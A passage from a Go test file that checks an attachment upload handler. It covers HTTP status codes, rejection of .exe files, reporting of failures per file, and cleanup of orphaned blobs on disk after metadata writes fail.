				"boom.log": "upload failed",
			},
		},
		{
			name:       "caller rejections alone are a 400",
			files:      []uploadFile{rejected},
			failNames:  nil,
			wantStatus: http.StatusBadRequest,
			wantStored: 0,
			wantFailures: map[string]string{
				"bad.exe": "files with a .exe extension are not accepted",
			},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv, _ := attachmentTestServer(t)

			dir := t.TempDir()
			as, err := NewLocalDiskAttachmentStore(dir)
			if err != nil {
				t.Fatalf("NewLocalDiskAttachmentStore: %v", err)
			}
			srv.SetAttachmentStore(as)
			srv.SetWebChatStore(createAttachmentFailingStore{
				WebChatStore: srv.webChatStore,
				failNames:    tc.failNames,
			})

			rec := uploadAttachments(t, srv, tc.files)
			if rec.Code != tc.wantStatus {
				t.Fatalf("status = %d, want %d: %s", rec.Code, tc.wantStatus, rec.Body.String())
			}
			resp := decodeUploadResponse(t, rec)
			if len(resp.Attachments) != tc.wantStored {
				t.Fatalf("stored %d files, want %d: %s", len(resp.Attachments), tc.wantStored, rec.Body.String())
			}
			if len(resp.Failures) != len(tc.wantFailures) {
				t.Fatalf("failures = %+v, want %d entries", resp.Failures, len(tc.wantFailures))
			}
			for _, f := range resp.Failures {
				want, ok := tc.wantFailures[f.Name]
				if !ok {
					t.Errorf("unexpected failure entry for %q: %q", f.Name, f.Error)
					continue
				}
				if f.Error != want {
					t.Errorf("%s: failure text = %q, want %q", f.Name, f.Error, want)
				}
			}

			// Every blob on disk must belong to a stored attachment: a file
			// whose metadata write failed must not survive the request.
			blobs := countStoredBlobs(t, dir)
			if len(blobs) != tc.wantStored {
				t.Fatalf("on disk: %v, want exactly the %d files that got a row", blobs, tc.wantStored)
			}
			for _, name := range blobs {
				if tc.failNames[name] {
					t.Errorf("%s is still on disk with no row to reach it", name)
				}
			}
		})
	}
}
